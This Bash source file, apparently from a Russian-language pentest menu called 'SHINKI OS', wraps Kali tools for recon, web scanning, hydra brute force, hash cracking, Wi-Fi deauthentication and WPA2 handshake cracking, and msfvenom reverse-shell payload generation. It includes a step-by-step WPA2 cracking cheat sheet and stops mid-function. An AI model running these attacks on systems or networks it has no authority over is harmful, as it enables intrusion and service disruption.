#!/usr/bin/env bash
# SHINKI OS — подменю разделов

# ===========================================================================
# 1. РАЗВЕДКА
# ===========================================================================
menu_recon() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bРАЗВЕДКА%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf ' 1)  ping           — проверка доступности\n'
        printf ' 2)  whois          — регистрационные данные домена\n'
        printf ' 3)  dig            — DNS-записи\n'
        printf ' 4)  host / dnsrecon— разведка DNS\n'
        printf ' 5)  traceroute     — маршрут до цели\n'
        printf ' 6)  nmap -sV       — быстрый скан с версиями\n'
        printf ' 7)  nmap -A        — агрессивный скан (ОС+версии)\n'
        printf ' 8)  nmap -p-       — скан всех портов\n'
        printf ' 9)  whatweb        — определение веб-стека\n'
        printf ' 10) theHarvester   — сбор e-mail/поддоменов\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1) t=$(read_target); run_tool ping -c 4 "$t" ;;
            2) t=$(read_target); run_tool whois "$t" ;;
            3) d=$(read_target); run_tool dig any "$d" ;;
            4)
                d=$(read_target)
                if command -v dnsrecon >/dev/null 2>&1; then run_tool dnsrecon -d "$d"
                else run_tool host "$d"; fi ;;
            5) t=$(read_target); run_tool traceroute -m 20 "$t" ;;
            6) t=$(read_target); run_tool nmap -sV "$t" ;;
            7) t=$(read_target); run_tool nmap -A "$t" ;;
            8) t=$(read_target); run_tool nmap -p- "$t" ;;
            9) t=$(read_target); run_tool whatweb "$t" ;;
            10) d=$(read_target); run_tool theHarvester -d "$d" -b all ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
        [[ "$c" != "0" ]] && log_report "[recon] ${c}"
    done
}

# ===========================================================================
# 2. ВЕБ-ТЕСТЫ
# ===========================================================================
menu_web() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bВЕБ-ТЕСТЫ%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf ' 1)  curl          — быстрая проверка заголовков\n'
        printf ' 2)  httpx         — информация об HTTP-сервисах\n'
        printf ' 3)  nikto         — скан уязвимостей сервера\n'
        printf ' 4)  gobuster/dirb — перебор директорий\n'
        printf ' 5)  sqlmap        — тест на SQL-инъекции\n'
        printf ' 6)  wpscan        — аудит WordPress\n'
        printf ' 7)  nuclei        — шаблонный скан\n'
        printf ' 8)  nmap http     — NSE-скрипты для HTTP\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1) u=$(read_target); run_tool curl -I "$u" ;;
            2) u=$(read_target); run_tool httpx -u "$u" ;;
            3) u=$(read_target); run_tool nikto -h "$u" ;;
            4)
                u=$(read_target)
                if command -v gobuster >/dev/null 2>&1; then
                    run_tool gobuster dir -u "$u" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
                else
                    run_tool dirb "$u"
                fi ;;
            5) u=$(read_target); run_tool sqlmap -u "$u" --batch ;;
            6) u=$(read_target); run_tool wpscan --url "$u" ;;
            7) u=$(read_target); run_tool nuclei -u "$u" ;;
            8) t=$(read_target); run_tool nmap -p 80,443 --script=http-enum,http-headers "$t" ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
        [[ "$c" != "0" ]] && log_report "[web] ${c}"
    done
}

# ===========================================================================
# 3. ПАРОЛИ И ХЕШИ
# ===========================================================================

# Генератор словарей (crunch) с защитой от "съедания диска"
wizard_crunch() {
    printf '%b───── ГЕНЕРАТОР СЛОВАРЕЙ (crunch) ─────%b\n' "$C_CYAN" "$C_RESET"
    printf ' Что это: создаёт файл со ВСЕМИ паролями из выбранных символов.\n'
    printf ' Пример:  4 6 abc      → пароли длиной от 4 до 6 из букв a,b,c\n'
    printf ' Тест:    4 4 abc      → 81 строка, почти мгновенно\n'
    printf ' Для чего: потом словарь отдаёте в hashcat / john / hydra.\n'
    printf '%b ВАЖНО:  каждый плюс к длине/символам = x26 объёма.%b\n' "$C_BOLD" "$C_RESET"
    printf '         Бездумный запуск жрёт ТЕРАБАЙТЫ и часы — ниже стоит лимит.\n'
    hr
    read -r -p "Длина пароля, от [4]: " mn; mn="${mn:-4}"
    read -r -p "Длина пароля, до [6]: " mx; mx="${mx:-6}"
    [[ "$mn" =~ ^[0-9]+$ ]] || mn=4
    [[ "$mx" =~ ^[0-9]+$ ]] || mx=6
    [[ "$mn" -gt "$mx" ]] && mx=$mn
    (( mx > 8 )) && warn "Свыше 8 символов — генерация займёт часы/дни. Готовьтесь к Ctrl+C."
    read -r -p "Набор символов (abc123 / спец+заглавные): " cs
    cs="${cs:-abcdefghijklmnopqrstuvwxyz}"
    read -r -p "Файл вывода [${HOME}/shinki_words.txt]: " out
    out="${out:-$HOME/shinki_words.txt}"
    local lines="?" size="?" big=0
    if command -v python3 >/dev/null 2>&1; then
        read -r lines size < <(python3 - "$mn" "$mx" "$cs" <<'PY'
import sys
mn, mx, cs = int(sys.argv[1]), int(sys.argv[2]), sys.argv[3]
n = len(set(cs))
if n == 0:
    print(0, 0)
else:
    lines = sum(n ** k for k in range(mn, mx + 1))
    size = sum((k + 1) * (n ** k) for k in range(mn, mx + 1))  # +1 байт на перевод строки
    print(lines, size)
PY
)
        [[ "$lines" =~ ^[0-9]+$ ]] && [[ "$size" =~ ^[0-9]+$ ]] \
            && printf ' Оценка: %s строк · размер ~ %s → файл %s\n' "$lines" "$(human_size "$size")" "$out"
        [[ "$size" =~ ^[0-9]+$ ]] && (( size > 314572800 )) && big=1
        [[ "$lines" =~ ^[0-9]+$ ]] && (( lines > 20000000 )) && big=1
    fi
    if (( big )); then
        warn "Генерация ОЧЕНЬ БОЛЬШАЯ: заполнит диск и займёт часы."
        read -r -p "Всё равно запустить? [y/N]: " go
        go="${go:-n}"
    else
        read -r -p "Запустить crunch? [y/N]: " go
        go="${go:-n}"
    fi
    if [[ "$go" =~ ^[YyДд]$ ]]; then
        run_tool crunch "$mn" "$mx" "$cs" -o "$out"
    else
        info "Отменено. Совет: длина 4–6, набор по-меньше. Запустить 4 4 abc просто ради теста."
        pause
    fi
}

menu_pass() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bПАРОЛИ И ХЕШИ%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf ' 1)  hash-analyze   — попытка определить тип хеша\n'
        printf ' 2)  hashcat        — взлом хеша на GPU (маска/словарь)\n'
        printf ' 3)  john           — взлом хеша (автоопределение)\n'
        printf ' 4)  hydra          — перебор на логин-форме/SSH\n'
        printf ' 5)  crunch         — генерация словаря\n'
        printf ' 6)  cewl           — словарь из сайта цели\n'
        printf ' 7)  rockyou        — путь к стандартному словарю\n'
        printf ' 8)  zip2john       — хеш из защищённого архива\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1)
                read -r -p "Хеш/файл: " h
                python3 "$LIB_DIR/hash_id.py" "$h" 2>/dev/null || warn "Нужен python3 + файл lib/hash_id.py"
                pause ;;
            2)
                read -r -p "Файл с хешами: " hf
                read -r -p "Wordlist (Enter = rockyou): " wl
                wl="${wl:-/usr/share/wordlists/rockyou.txt.gz}"
                run_tool hashcat -m 0 -a 0 "$hf" "$wl" ;;
            3)
                read -r -p "Файл с хешем: " hf
                run_tool john "$hf" ;;
            4)
                t=$(read_target)
                read -r -p "Сервис (ssh/ftp/http-post-form): " svc
                read -r -p "Пользователь: " user
                read -r -p "Wordlist: " wl
                wl="${wl:-/usr/share/wordlists/rockyou.txt}"
                run_tool hydra -l "$user" -P "$wl" "$t" "$svc" ;;
            5)
                wizard_crunch ;;
            6)
                u=$(read_target)
                read -r -p "Мин. длина слова: " l; l="${l:-4}"
                run_tool cewl -m "$l" "$u" ;;
            7)
                if [[ -f /usr/share/wordlists/rockyou.txt ]]; then
                    info "rockyou есть: /usr/share/wordlists/rockyou.txt"
                elif [[ -f /usr/share/wordlists/rockyou.txt.gz ]]; then
                    warn "rockyou сжат. Распаковать:  sudo gunzip /usr/share/wordlists/rockyou.txt.gz"
                else
                    warn "rockyou не найден. Установка: sudo apt install wordlists"
                fi
                pause ;;
            8)
                read -r -p "Путь к .zip: " zf
                run_tool zip2john "$zf" ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
        [[ "$c" != "0" ]] && log_report "[pass] ${c}"
    done
}

# ===========================================================================
# 4. WIFI  (требует прав root)
# Захват сетей через airodump-ng — пошаговый ассистент
wizard_airodump() {
    printf '%bЧто это:%b захват Wi-Fi сетей поблизости (потом берём handshake).\n' "$C_CYAN" "$C_RESET"
    printf '%bКак работает:%b нужен интерфейс в режиме монитора (wlan0mon).\n' "$C_CYAN" "$C_RESET"
    printf '  Сначала: меню → 2 «airmon-ng start», а только потом сюда.\n'
    hr
    info "Интерфейсы сейчас:"
    iwconfig 2>/dev/null | grep -E "^\s*(wlan|wl|ath|mon|eth)" || ls /sys/class/net 2>/dev/null | tr '\n' ' '
    printf '\n'
    local have_wifi mon iface
    # Есть ли вообще беспроводной адаптер?
    have_wifi="$(iwconfig 2>/dev/null | grep -Eo '^(wlan|wl|ath|mon)[0-9]+' | head -1)"
    if [[ -z "$have_wifi" ]] && ! ls /sys/class/net 2>/dev/null | grep -qE '^(wlan|wl|ath|mon)[0-9]'; then
        warn "Wi-Fi-адаптера в системе НЕ ВИДНО (сейчас только проводная сеть)."
        printf '  Без беспроводного адаптера атаки по Wi-Fi невозможны.\n'
        printf '  Что нужно:\n'
        printf '   • USB Wi-Fi с поддержкой режима монитора\n'
        printf '     (напр. Alfa AWUS036ACH / AWUS036NCH, чип RTL8812AU)\n'
        printf '   • пробросить его в виртуалку: Устройства → USB → ваш адаптер (VirtualBox)\n'
        printf '   • проверить: iwconfig  → появится wlan0;  lsusb → виден адаптер\n'
        pause
        return
    fi
    mon="$(iwconfig 2>/dev/null | grep -i 'Mode:Monitor' | awk '{print $1}' | head -1)"
    if [[ -z "$mon" ]]; then
        warn "Режим монитора выключен. Включить?"
        read -r -p "airmon-ng start (нужен root)? [y/N]: " go
        if [[ "$go" =~ ^[YyДд]$ ]]; then
            need_root || return
            read -r -p "Интерфейс для монитора [wlan0]: " wi
            wi="${wi:-wlan0}"
            airmon-ng start "$wi" 2>&1 | tail -6
            sleep 1
            mon="$(iwconfig 2>/dev/null | grep -i 'Mode:Monitor' | awk '{print $1}' | head -1)"
            if [[ -z "$mon" ]]; then
                warn "Монитор не поднялся — похоже, драйвер не поддерживает этот адаптер."
                printf '  Смотрите вывод «airmon-ng start %s» выше и прислать сюда.\n' "$wi"
                pause
                return
            fi
        fi
    fi
    if [[ -n "$mon" ]]; then
        ok "Монитор готов: $mon"
        read -r -p "Интерфейс захвата (это $mon) [$mon]: " iface
        iface="${iface:-$mon}"
    else
        read -r -p "Интерфейс захвата: " iface
    fi
    printf ' Канал: если знаете — укажите (напр. 6). Enter = сканировать все каналы.\n'
    read -r -p "Канал (enter = все): " chan
    printf ' Файл захвата: сюда пишется .cap для aircrack-ng. Enter = не писать.\n'
    read -r -p "Префикс файла (напр. cap, enter = без): " f

    need_root || return
    local args=()
    [[ -n "$chan" ]] && args+=(-c "$chan")
    [[ -n "$f" ]] && args+=(-w "$f")
    args+=(--band abg "$iface")
    info "Захват идёт. Останов: Ctrl+C. Запомните BSSID и канал своей сети."
    run_tool airodump-ng "${args[@]}"
}

# Шпаргалка: полный порядок аудита WPA2
wizard_wifi_cheat() {
    clear
    printf '%b───── ШПАРГАЛКА: АУДИТ WPA2 (%bтолько своя сеть%b) ─────%b\n' "$C_CYAN" "$C_RED" "$C_CYAN" "$C_RESET"
    printf '%b 1.%b Посмотреть интерфейсы:            iwconfig                (ищи wlan0)\n' "$C_GREEN" "$C_RESET"
    printf '%b 2.%b Включить монитор:                 sudo airmon-ng start wlan0   → появится wlan0mon\n' "$C_GREEN" "$C_RESET"
    printf '%b 3.%b Обзор сетей (меню, пункт 3):      sudo airodump-ng wlan0mon\n' "$C_GREEN" "$C_RESET"
    printf '        жди вверху СВОЮ сеть; запомни BSSID (роутер) и канал CH\n'
    printf '%b 4.%b Точечный захват:                  sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon\n' "$C_GREEN" "$C_RESET"
    printf '%b 5.%b Выбить клиента (меню, пункт 5):    sudo aireplay-ng -0 5 -a <BSSID> wlan0mon\n' "$C_GREEN" "$C_RESET"
    printf '        клиент переподключится → в окне шага 4 появится "WPA handshake"\n'
    printf '%b 6.%b Взлом (меню, пункт 4):            sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt cap-01.cap\n' "$C_GREEN" "$C_RESET"
    hr
    printf ' Всё это есть в меню Wi-Fi. Для чужой сети — письменное разрешение.\n'
    pause
}

# ===========================================================================
menu_wifi() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bWIFI%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf '%bТолько для сетей, к которым у вас есть разрешение!%b\n' "$C_YELLOW" "$C_RESET"
        hr
        printf ' 1)  iwconfig           — какие есть интерфейсы\n'
        printf ' 2)  airmon-ng start    — включить режим монитора\n'
        printf ' 3)  airodump-ng        — захват сетей (шаг за шагом)\n'
        printf ' 4)  aircrack-ng        — взлом WPA/WEP из .cap\n'
        printf ' 5)  aireplay-ng        — деаутентификация клиента\n'
        printf ' 6)  wifite             — авто-взлом в один запуск\n'
        printf ' 7)  airmon-ng stop     — выключить режим монитора\n'
        printf ' 8)  ШПАРГАЛКА Wi-Fi    — полный порядок действий\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1) run_tool iwconfig ;;
            2)
                need_root || continue
                printf ' Что это: переводит беспроводной интерфейс (wlan0) в режим\n'
                printf ' монитора. После этого он называется wlan0mon.\n'
                read -r -p "Интерфейс [wlan0]: " iface
                iface="${iface:-wlan0}"
                run_tool airmon-ng start "$iface" ;;
            3) need_root || continue; wizard_airodump ;;
            4)
                need_root || continue
                printf ' Что это: перебор пароля по захваченному handshake.\n'
                printf ' Нужно: файл .cap от airodump-ng, где виден "WPA handshake".\n'
                hr
                read -r -p "Путь к .cap (напр. cap-01.cap): " cap
                read -r -p "Словарь [rockyou]: " wl
                wl="${wl:-/usr/share/wordlists/rockyou.txt}"
                run_tool aircrack-ng -w "$wl" "$cap" ;;
            5)
                need_root || continue
                printf ' Что это: выбивает клиента из сети, чтобы поймать повторный\n'
                printf ' handshake для aircrack-ng. БССID и Client — из окна airodump-ng.\n'
                hr
                read -r -p "Интерфейс [wlan0mon]: " iface
                iface="${iface:-wlan0mon}"
                read -r -p "BSSID роутера: " bssid
                read -r -p "Client (enter = broadcast): " st
                st="${st:-FF:FF:FF:FF:FF:FF}"
                run_tool aireplay-ng -0 3 -a "$bssid" -c "$st" "$iface" ;;
            6)
                need_root || continue
                printf ' Что это: wifite делает всё сам — захват, handshake, словарь.\n'
                printf ' Запуск: выбираете сеть из списка и ждёте.\n'
                run_tool wifite ;;
            7)
                need_root || continue
                printf ' Что это: выключает режим монитора, возвращает интерфейс.\n'
                read -r -p "Интерфейс [wlan0mon]: " iface
                iface="${iface:-wlan0mon}"
                run_tool airmon-ng stop "$iface" ;;
            8) wizard_wifi_cheat ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
        [[ "$c" != "0" ]] && log_report "[wifi] ${c}"
    done
}

# ===========================================================================
# 5. ЭКСПЛУАТАЦИЯ
# ===========================================================================
menu_exploit() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bЭКСПЛУАТАЦИЯ%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf '%bТолько в рамках авторизованных тестов!%b\n' "$C_YELLOW" "$C_RESET"
        hr
        printf ' 1)  searchsploit  — поиск готовых эксплойтов\n'
        printf ' 2)  msfconsole    — запуск Metasploit\n'
        printf ' 3)  msfvenom      — генерация payload\n'
        printf ' 4)  setoolkit     — Social Engineering Toolkit\n'
        printf ' 5)  metasploit aux — вспомогательные модули\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1) read -r -p "Запрос (напр. apache 2.4.49): " q; run_tool searchsploit "$q" ;;
            2) need_root || continue; run_tool msfconsole ;;
            3)
                read -r -p "Платформа (windows/linux): " w; w="${w:-linux}"
                read -r -p "Архитектура (x64/x86): " a; a="${a:-x64}"
                read -r -p "LHOST: " lh; lh="${lh:-127.0.0.1}"
                read -r -p "LPORT: " lp; lp="${lp:-4444}"
                run_tool msfvenom -p "${w}/${a}/meterpreter/reverse_tcp" LHOST="$lh" LPORT="$lp" -f exe -o "/tmp/payload_${w}_${a}.exe" ;;
            4) need_root || continue; run_tool setoolkit ;;
            5) need_root || continue; run_tool msfconsole -q -x "show auxiliary" ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
        [[ "$c" != "0" ]] && log_report "[exploit] ${c}"
    done
}

# ===========================================================================
# 6. ЗАМЕТКИ / ОТЧЁТ
# ===========================================================================
menu_notes() {
    while true; do
        clear_top
        printf ' МЕНЮ -> %bЗАМЕТКИ / ОТЧЁТ%b\n' "$C_GREEN" "$C_RESET"
        hr
        printf ' 1)  Список целей\n'
        printf ' 2)  Добавить цель\n'
        printf ' 3)  Новая заметка\n'
        printf ' 4)  Смотреть заметки\n'
        printf ' 5)  Редактировать отчёт\n'
        printf ' 6)  Смотреть отчёт\n'
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор: " c || break
        case "$c" in
            1)
                if [[ -s "$TARGETS_FILE" ]]; then cat -n "$TARGETS_FILE";
                else warn "Целей пока нет"; fi
                pause ;;
            2)
                read -r -p "Цель: " t
                printf '%s\n' "$t" >> "$TARGETS_FILE"
                ok "Цель добавлена: $t" ;;
            3)
                read -r -p "Имя заметки (без пробелов): " n
                n="${n:-note_$(date +%H%M%S)}"
                f="$NOTES_DIR/$n.txt"
                printf '%s\n' "# $n — $(date '+%Y-%m-%d %H:%M')" > "$f"
                ${EDITOR:-nano} "$f"
                ok "Заметка создана: $f" ;;
            4)
                echo "--- Заметки в $NOTES_DIR ---"
                for f in "$NOTES_DIR"/*.txt; do
                    [[ -f "$f" ]] && echo "  $(basename "$f")  [$(wc -l < "$f") строк]"
                done
                read -r -p "Открыть какую (Enter = пропустить)? " n
                [[ -n "$n" ]] && [[ -f "$NOTES_DIR/$n.txt" ]] && ${EDITOR:-nano} "$NOTES_DIR/$n.txt" ;;
            5) ${EDITOR:-nano} "$REPORT_FILE" ;;
            6)
                if [[ -s "$REPORT_FILE" ]]; then cat "$REPORT_FILE"; else warn "Отчёт пуст"; fi
                pause ;;
            0) return ;;
            *) warn "Неизвестный пункт" ;;
        esac
    done
}

# ===========================================================================
# 7. ПРОВЕРКА ИНСТРУМЕНТОВ
# ===========================================================================
KEY_TOOLS=(nmap whois dig host traceroute curl whatweb nikto sqlmap gobuster dirb wpscan nuclei hydra john hashcat crunch cewl aircrack-ng airmon-ng airodump-ng msfconsole searchsploit msfvenom setoolkit wifite iwconfig httpx dnsrecon theHarvester)

menu_checks() {
    clear_top
    printf ' МЕНЮ -> %bПРОВЕРКА ИНСТРУМЕНТОВ%b\n' "$C_GREEN" "$C_RESET"
    hr
    printf '%b  УСТАНОВЛЕНО    ИНСТРУМЕНТ%b\n' "$C_DIM" "$C_RESET"
    local present=0 missing=0 t
    for t in "${KEY_TOOLS[@]}"; do
        if command -v "$t" >/dev/null 2>&1; then
            printf ' [%b✓%b] %-20s\n' "$C_GREEN" "$C_RESET" "$t"
            ((present++))
        else
            printf ' [%bx%b] %-20s\n' "$C_RED" "$C_RESET" "$t"
            ((missing++))
        fi
    done
    hr
    printf ' Установлено: %b%d%b   Отсутствует: %b%d%b\n' "$C_GREEN" "$present" "$C_RESET" "$C_RED" "$missing" "$C_RESET"
    if (( missing > 0 )); then
        printf '%bГрупповая установка отсутствующих:  sudo apt update && sudo apt install -y kali-linux-headless%b\n' "$C_DIM" "$C_RESET"
    fi
    pause
}

# ===========================================================================
# 8. КАТАЛОГ ИНСТРУМЕНТОВ
# ===========================================================================
menu_catalog() {
    local catfile="$DATA_DIR/catalog.txt"
    if [[ ! -f "$catfile" ]]; then
        err "Каталог не найден: $catfile"
        pause
        return
    fi
    while true; do
        clear_top
        printf ' МЕНЮ -> %bКАТАЛОГ ИНСТРУМЕНТОВ%b (все Kali)\n' "$C_GREEN" "$C_RESET"
        hr
        local cats
        cats=$(cut -d'|' -f1 "$catfile" | sort -u)
        local i=1
        declare -A __cat_map
        while IFS= read -r ct; do
            [[ -z "$ct" ]] && continue
            printf ' %d)  %s\n' "$i" "$ct"
            __cat_map[$i]="$ct"
            ((i++))
        done <<< "$cats"
        hr
        printf ' 0)  Назад\n'
        read -r -p "Выбор категории: " c || break
        if [[ "$c" == "0" ]]; then return; fi
        local sel="${__cat_map[$c]:-}"
        if [[ -z "$sel" ]]; then warn "Неизвестный пункт"; continue; fi
        clear_top
        printf ' КАТЕГОРИЯ: %b%s%b\n' "$C_CYAN" "$sel" "$C_RESET"
        hr
        local tool desc marker
        while IFS='|' read -r _cat tool desc; do
            [[ "$_cat" == "$sel" ]] || continue
            if command -v "$tool" >/dev/null 2>&1; then
                marker="[${C_GREEN}✓${C_RESET}]"
            else
                marker="[${C_RED}x${C_RESET}]"
            fi
            printf ' %s  %-18s%b %s\n' "$marker" "$tool" "$C_DIM" "$desc"
        done < "$catfile"
        hr
        pause
    done
}

# ===========================================================================
# КОМАНДЫ СЛОВАМИ — интерпретатор запросов
# ===========================================================================
# Достаёт из фразы цель (IP / домен / URL), если она там есть
extract_target() {
    local x="$1" t
    t="$(printf '%s' "$x" | grep -oE 'https?://[^[:space:]]+' | head -1)"
    [[ -n "$t" ]] && { printf '%s' "$t"; return; }
    t="$(printf '%s' "$x" | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | head -1)"
    [[ -n "$t" ]] && { printf '%s' "$t"; return; }
    printf '%s' "$x" | grep -oE '[a-z0-9-]+(\.[a-z0-9-]+){1,}' | head -1
}

wizard_recon() {
    local t="$1"
    if [[ -z "$t" ]]; then
        printf ' Сканируем что? IP или домен: '; read -r t
    fi
    [[ -z "$t" ]] && { err "Нет цели."; pause; return; }
    ok "Скан $t (nmap -sV -Pn)..."
    run_tool nmap -sV -Pn "$t"
}

wizard_web() {
    local u="$1"
    if [[ -z "$u" ]]; then
        printf ' URL сайта: '; read -r u
    fi
    [[ -z "$u" ]] && { err "Нет URL."; pause; return; }
    [[ "$u" == http* ]] || u="http://$u"
    run_tool whatweb "$u"
    printf ' Дальше? Проверить SQL-инъекции (sqlmap) [y/N]: '; read -r a
    [[ "$a" =~ ^[YyДд]$ ]] && run_tool sqlmap -u "$u" --batch
    printf ' Скан уязвимостей сервера (nikto) [y/N]: '; read -r a
    [[ "$a" =~ ^[YyДд]$ ]] && run_tool nikto -h "$u"
}

wizard_hash() {
    local h="$1"
    if [[ -z "$h" ]]; then
        printf ' Вставь хеш (строку): '; read -r h
    fi
    [[ -z "$h" ]] && { err "Не введён хеш."; pause; return; }
    info "Определяю тип хеша..."
    python3 "$LIB_DIR/hash_id.py" "$h"
    printf ' Взломать через john? [y/N]: '; read -r a
    if [[ "$a" =~ ^[YyДд]$ ]]; then
        local f="$STATE_HOME/tmp_hash.txt"
        printf '%s\n' "$h" > "$f"
        run_tool john "$f"
        info "Расшифрованные: $(john --show "$f" 2>/dev/null | grep -c ':')"
    fi
}

wizard_brute() {
    local t="$1"
    if [[ -z "$t" ]]; then
        printf ' Хост: '; read -r t
    fi
    [[ -z "$t" ]] && { err "Нет хоста."; pause; return; }
    printf ' Сервис (ssh/ftp/http-post-form): '; read -r svc
    svc="${svc:-ssh}"
    printf ' Логин: '; read -r user
    printf ' Словарь (Enter = rockyou): '; read -r wl
    wl="${wl:-/usr/share/wordlists/rockyou.txt}"
    run_tool hydra -l "$user" -P "$wl" "$t" "$svc"
}

wizard_wifi() {
    need_root || return
    warn "Wi-Fi-атаки. Только на свои сети!"
    printf ' Интерфейс (Enter = wlan0mon): '; read -r iface
    iface="${iface:-wlan0mon}"
    run_tool airodump-ng "$iface"
}

# Русский ввод в терминале: полная настройка раскладки и локали
# (консоль tty + GNOME + XFCE + X11), делается навсегда
fix_russian() {
    clear
    info "Полная настройка русского ввода..."
    info "Если спросит пароль sudo — введите его (латинские буквы подойдут)."
    hr

    local need_sudo=""
    if [[ "$(id -u)" != 0 ]] && command -v sudo >/dev/null 2>&1; then
        need_sudo="sudo"
    fi

    # 1) Пакеты и русская локаль (пропускается, если всё уже стоит)
    local need_pkgs=0
    command -v setupcon >/dev/null 2>&1 || need_pkgs=1
    locale -a 2>/dev/null | grep -qi '^ru_RU' || need_pkgs=1
    if (( need_pkgs )); then
        info "[1/4] Ставлю locales и console-setup (1–2 минуты). Прогресс виден:"
        $need_sudo apt-get update -y >/dev/null 2>&1 || true
        $need_sudo apt-get install -y locales console-setup keyboard-configuration || true
        printf 'ru_RU.UTF-8 UTF-8\n' | $need_sudo tee -a /etc/locale.gen >/dev/null 2>&1 || true
        $need_sudo locale-gen ru_RU.UTF-8 >/dev/null 2>&1 || true
    else
        info "[1/4] Пакеты и локаль ru_RU уже есть — пропускаю установку."
    fi
    printf 'LANG=ru_RU.UTF-8\n' | $need_sudo tee /etc/default/locale >/dev/null 2>&1 || true
    ok "Локаль ru_RU.UTF-8 прописана в /etc/default/locale."

    # 2) Раскладка системы (консоль и X стартуют с us,ru + Alt+Shift)
    info "[2/4] Пишу раскладку us,ru в /etc/default/keyboard..."
    local kb='XKBMODEL="pc105"
XKBLAYOUT="us,ru"
XKBVARIANT=","
XKBOPTIONS="grp:alt_shift_toggle"
BACKSPACE="guess"
'
    if [[ -n "$need_sudo" ]]; then
        printf '%s' "$kb" | sudo bash -c 'cat > /etc/default/keyboard'
    else
        printf '%s' "$kb" > /etc/default/keyboard
    fi
    ok "/etc/default/keyboard: us,ru (переключение Alt+Shift)."

    # 3) Применяем сейчас
    info "[3/4] Применяю раскладку к текущей сессии..."
    if [[ -n "$DISPLAY" ]] && command -v setxkbmap >/dev/null 2>&1; then
        setxkbmap -layout us,ru -option grp:alt_shift_toggle 2>/dev/null
        ok "Текущая X-сессия: us,ru (Alt+Shift)."
    fi
    if command -v gsettings >/dev/null 2>&1 \
        && gsettings get org.gnome.desktop.input-sources sources >/dev/null 2>&1; then
        gsettings set org.gnome.desktop.input-sources sources "[('xkb','us'),('xkb','ru')]" 2>/dev/null
        ok "GNOME: русская раскладка добавлена (переключение Super+Space или Alt+Shift)."
    fi
    if command -v xfconf-query >/dev/null 2>&1; then
        xfconf-query -c keyboard-layout -p /Default/XkbLayout -s "us,ru" 2>/dev/null
        xfconf-query -c keyboard-layout -p /Default/XkbOptions -s "grp:alt_shift_toggle" 2>/dev/null
        ok "XFCE: раскладка us,ru (Alt+Shift)."
    fi
    if [[ -t 1 ]] && [[ -z "$DISPLAY" ]]; then
        $need_sudo setupcon 2>/dev/null || $need_sudo loadkeys ru 2>/dev/null
        ok "Консоль (tty): раскладка применена, переключение Alt+Shift."
    fi

    # 4) Локаль для будущих терминалов
    info "[4/4] Пишу локаль в ~/.bashrc..."
    if ! grep -q 'LANG=ru_RU' "$HOME/.bashrc" 2>/dev/null; then
        printf '\n# SHINKI: русская локаль\nexport LANG=ru_RU.UTF-8\nexport LC_ALL=ru_RU.UTF-8\n' >> "$HOME/.bashrc"
    fi
    export LANG=ru_RU.UTF-8 LC_ALL=ru_RU.UTF-8
    ok "Готово."

    hr
    printf '%b ВАЖНО:%b теперь раскладок ДВЕ: латинская и русская.\n' "$C_BOLD" "$C_RESET"
    printf ' Переключение:  %bAlt+Shift%b  (в GNOME также %bSuper+Space%b).\n' "$C_GREEN" "$C_RESET" "$C_GREEN" "$C_RESET"
    printf ' Направление:  EN -> RU и обратно.\n'
    printf ' Как проверить: нажмите Alt+Shift, затем наберите "привет".\n'
    hr
    printf ' Если всё равно не печатается русский:\n'
    printf '  • проверьте висю-карту хоста: раскладка гостя должна быть своя,\n'
    printf '    а не "как у хоста" (VirtualBox не трогает Alt+Shift).\n'
    printf '  • в терминале: Правка → Профиль → шрифт DejaVu Sans Mono.\n'
    printf '  • страховка-обход: вставьте русский текст через Ctrl+Shift+V даже без раскладки.\n'
    pause
}

cmd_help() {
    cat <<'HELP'
 Команды можно писать ПО-АНГЛИЙСКИ (кириллица не обязательна):
   crack hash 5f4dcc3b5aa765d61d8327deb882cf99
   crack password <hash>
   scan site https://site.ru
   scan host 192.168.1.1
   scan ports 192.168.1.1
   brute ssh 192.168.1.1
   wifi
   keyboard            (настройка русской раскладки)
   help / menu

 Или меню по цифрам — вообще без ввода слов.
 По-русски тоже работает: "расшифровать хеш <хеш>", "просканировать сайт <url>".
HELP
    pause
}

# Главный разбор фразы
parse_cmd() {
    local cmd="$1" low target
    [[ -z "$cmd" ]] && return 0
    low="$(printf '%s' "$cmd" | tr '[:upper:]' '[:lower:]')"
    target="$(extract_target "$low")"

    if [[ "$low" =~ (^|[^a-z])ai([^a-z]|$)|ai[[:space:]]*hacker|ai-хакер|ии-хакер|нейросет|gpt|llm ]]; then
        ai_hacker
    elif [[ "$low" =~ (^|[^a-z])wifi|wireless|aircrack|airodump|monitor|монитор|беспроводн ]]; then
        wizard_wifi
    elif [[ "$low" =~ brute|bruteforce|hydra|брут|перебор|подбор|перебрать ]]; then
        wizard_brute "$target"
    elif [[ "$low" =~ crack|hash|password|passwd|decrypt|хеш|расшифр|взлом|ломай|парол ]]; then
        local h="$target"
        # если цели нет — ищем хеш (hex-строка 16+ символов) прямо во фразе
        if [[ -z "$h" || ! "$h" =~ ^[a-f0-9]{16,}$ ]]; then
            h="$(printf '%s' "$cmd" | grep -oiE '[a-f0-9]{16,}' | tail -1)"
        fi
        wizard_hash "$h"
